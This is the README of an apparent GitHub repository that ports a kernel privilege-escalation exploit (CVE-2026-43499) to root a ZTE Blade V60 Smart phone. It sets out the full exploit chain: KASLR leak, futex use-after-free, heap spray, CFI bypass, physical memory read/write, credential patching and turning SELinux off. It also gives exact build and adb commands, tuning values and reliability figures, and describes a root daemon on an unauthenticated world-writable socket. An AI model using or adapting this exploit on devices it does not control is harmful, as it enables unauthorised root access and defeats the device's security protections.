# zte-z2359-root

Root for the **ZTE Blade V60 Smart (`Z2359`)**: a working port of the CVE-2026-43499 (GhostLock) local privilege escalation, with an embedded `su` daemon. The kernel offsets (`target.h`) are calibrated to this device's kernel.

Fork of [woshimaniubi8/CVE-2026-43499-root-KernelSU](https://github.com/woshimaniubi8/CVE-2026-43499-root-KernelSU) @ `3d6ef60`, adapted for the Z2359. Upstream ships embedded KernelSU late-load; on this device that path is not viable (see Status), so root comes from the embedded standalone `su --daemon`.

## Device

| | |
|---|---|
| Model | ZTE Blade V60 Smart, `Z2359` |
| SoC | Unisoc T606 (`ums9230`) |
| Android | 13 |
| Kernel | `5.4.276-android12-9-gb3b92685b181` (arm64, CFI_CLANG + LTO) |
| Bootloader | locked; no partition modified |
| Target header | `src/targets/zte_z2359/target.h` |
| Reference build | `build/zte_z2359/bin/preload.so` — 4,717,584 B, SHA-256 `A4F7394F053A2638C2743947351EE12D2A30A93616245940ED30C3E30A9EE14D` |

## Status

| Item | State |
|---|---|
| `pselect54` → `rt_mutex_adjust_prio_chain` → `rb_erase` → `ashmem_misc.fops` | works |
| CFI stage + pipe physical R/W | works |
| `cred` / SELinux patch (`selinux_state.enforcing` → 0) | works |
| `su_daemon`: uid 0, `u:r:kernel:s0`, SELinux Permissive | works |
| KernelSU late-load | not viable — no `kernelsu.ko` for KMI `android12-5.4` and `CONFIG_MODULE_SIG_FORCE=y` |
| Survives `adb tcpip 5555` / `adbd` restarts | yes — daemon and keeper moved to the root cgroup v2 |
| Survives reboot | no — root lives in RAM only |

Reliability on the reference device (build `A4F7394F…`), first attempt after a clean boot: `hunt17` 3/3, `hunt18` 5/5, `hunt19` 1/1 — 0 misses, 0 panics. A clean miss leaves the phone unrooted; reboot before retrying.

## How it works

Everything happens inside `preload.so`, loaded with `LD_PRELOAD` into a normal process (`toybox id`):

1. **`slide.c`** — `pselect` KASLR slide leak.
2. **`main.c` + `fops.c` (`PI_ROUTE=1`)** — futex `PI` waiter UAF: `waiter->task = &init_task`, forged waiter on the `futex_wait_requeue_pi` stack geometry (`SP0-0x1C0`), KernelSnitch on the freed `mm_struct` slab, `rb_erase` write to `ashmem_misc.fops`.
3. **Reclaim** — `reclaim_sv[3][2]` socket pairs (4096 sends) plus an anonymous MOVABLE spray (32768 pages = 128 MiB) so the forged `fops` page lands in the freed slab.
4. **CFI stage** — configfs R/W through the fake fops with valid jump-table slots (`CFI_*_OFF`).
5. **`pipe.c`** — pipe-buffer physical read/write (`find_pipe_buffer`, `install_pipe_physrw`).
6. **`root.c`** — cred patch (uid 0, full caps), seccomp, `selinux_state.enforcing` (+1) → permissive.
7. **`preload.c`** — installer writes `ksud` and `su` to `/data/local/tmp`, starts `su --daemon`, then moves the daemon and the keeper (`ll_pg_keeper`) to the root cgroup v2 (`/sys/fs/cgroup/cgroup.procs`).
8. **`su_daemon.c`** — small `su` daemon: commands arrive on `/data/local/tmp/temp_su.sock` and run as root (`u:r:kernel:s0`).

## Layout

```text
├── Makefile                     # make PROJECT=zte_z2359
├── build/embed/ksud             # KernelSU userspace binary embedded by src/ksud_blob.S (needed to link)
├── src/
│   ├── main.c                   # exploit flow (PI route)
│   ├── fops.c                   # pselect / FOPS route
│   ├── slide.c                  # KASLR slide leak
│   ├── pipe.c                   # pipe-buffer physical R/W
│   ├── root.c                   # cred / seccomp / SELinux patch
│   ├── preload.c                # LD_PRELOAD constructor, installer, cgroup move
│   ├── su_daemon.c              # embedded su daemon (built to build/embed/su_daemon_aarch64_pie)
│   ├── ksud_blob.S, su_blob.S   # .incbin blobs
│   ├── kernelsnitch/            # heap-grooming helpers
│   └── targets/
│       ├── zte_z2359/target.h   # offsets for 5.4.276 (this device)
│       └── rodin/target.h       # upstream reference target
└── tools/                       # generate_target.py + vendor generators
```

## Build

Requirements: Android NDK (r30 used for the reference build; r29+ should work) and `make`. Point `ANDROID_NDK_ROOT` at your NDK.

```bash
make PROJECT=zte_z2359 ANDROID_NDK_ROOT=/path/to/android-ndk-r30
```

Output: `build/zte_z2359/bin/preload.so`. The build also compiles `src/su_daemon.c` to `build/embed/su_daemon_aarch64_pie` and embeds it. Reference build (NDK r30): 4,717,584 B, SHA-256 `A4F7394F053A2638C2743947351EE12D2A30A93616245940ED30C3E30A9EE14D` — a different NDK version may change the hash, not the behaviour.

`build/embed/ksud` is required: `src/ksud_blob.S` pulls it in with `.incbin`. It is the only non-text file in the repo.

## Usage

Push the module and run the exploit as the **first attempt after a clean boot**:

```bash
adb push build/zte_z2359/bin/preload.so /data/local/tmp/preload.so
adb shell 'chmod 755 /data/local/tmp/preload.so'
adb shell 'PI_ROUTE=1 KSNITCH_THREADS=4 KSUD_DEFER_TO_PARENT=0 ROOT_PATCH_SELF=0 LD_PRELOAD=/data/local/tmp/preload.so /system/bin/toybox id'
```

Allow up to 300 s for the run. Do not set `RECLAIM_SLAB_GATE` or `CFG_DEBUG=1` in real runs; `RECLAIM_DEBUG=1` only adds diagnostic lines.

- **If the attempt misses** (`cfi pre_fops miss` ×20, `pipe-physrw-summary … done=0 root=0`): reboot the phone before trying again. Do not chain attempts on the same boot.
- **If `adb` does not list the phone after a reboot** (this is not a panic): `adb kill-server`, then `adb start-server`.

### Verify

```bash
adb shell '/data/local/tmp/su -c "id; cat /proc/self/attr/current; getenforce; id -u"'
# uid=0(root) gid=0(root) ... context=u:r:kernel:s0
# Permissive
# 0
adb shell 'ps -A -o PID,PPID,USER,NAME,ARGS | grep "su --daemon"'   # PPID 1, USER root
adb shell 'tail -n 15 /data/local/tmp/ksud.log'
# ... su daemon cgroup move daemon=<pid> ok=1 keeper=<pid> ok=1
# ... su daemon ready ok=1 pid=<pid>
# ... embedded su daemon ok=1 pid=<pid>
# ... installer process finished ok=1
adb shell 'cat /proc/<daemon_pid>/cgroup'                            # 0::/
adb shell 'ls -l /sys/fs/pstore/'                                    # empty
```

The `ksud late-load` step reports a failure (`Failed to get android12-5.4_kernelsu.ko from assets`); this is expected on this kernel. Root comes from `su --daemon`.

### Runtime knobs

| Variable | Default | Notes |
|---|---|---|
| `PI_ROUTE` | `0` — must be `1` in the run | selects the PI route |
| `KSNITCH_THREADS` | `4` | |
| `KSNITCH_COLLISIONS` | `12` | |
| `RECLAIM_PREFILL` | `256` | 0..2048 |
| `RECLAIM_DRAIN_PUSHES` | `15` | |
| `RECLAIM_SENDS` | `4096` | env up to 8192 |
| `RECLAIM_MOVABLE_PAGES` | `32768` (128 MiB) | 0..65536; `0` disables the spray |
| `KSUD_DEFER_TO_PARENT` | `1` — set `0` in the run | |
| `ROOT_PATCH_SELF` | `1` — set `0` in the run | |
| `RECLAIM_SLAB_GATE` | off | diagnostics only |
| `RECLAIM_DEBUG` | off | extra log lines only |

## Limitations

- **No persistence.** A reboot kills `su --daemon`, the keeper and the socket, and SELinux is back to Enforcing. The files left in `/data/local/tmp` are inert.
- Memory per attempt (until reboot): anonymous spray ≈ 256 MiB retained (2 of the 4 VMA slots) plus ≈ 17 MiB of `kmalloc-4k` skbs. A reboot frees everything.
- `su_daemon` listens on a `0666` socket with no `SO_PEERCRED` check — local root for anyone until reboot.
- Retrying without rebooting (`mm_struct` free slots > 0) is not reliable; reboot between attempts.
- Bootloader stays locked. Unlock + Magisk is the untested route to persistence.

## Credits

- Upstream: [woshimaniubi8/CVE-2026-43499-root-KernelSU](https://github.com/woshimaniubi8/CVE-2026-43499-root-KernelSU) (base commit `3d6ef60`); only the `zte_z2359` target and the `rodin` reference target are kept from its targets.
- Related: [Linuxoid-cn/CVE-2026-43499-Poc-Analysis](https://github.com/Linuxoid-cn/CVE-2026-43499-Poc-Analysis/), [x-spy/CVE-2026-43499-popsicle](https://github.com/x-spy/CVE-2026-43499-popsicle), [Colorful-glassblock/duchamp-root](https://github.com/Colorful-glassblock/duchamp-root)

## License

GPL-3.0 — see [LICENSE](LICENSE).
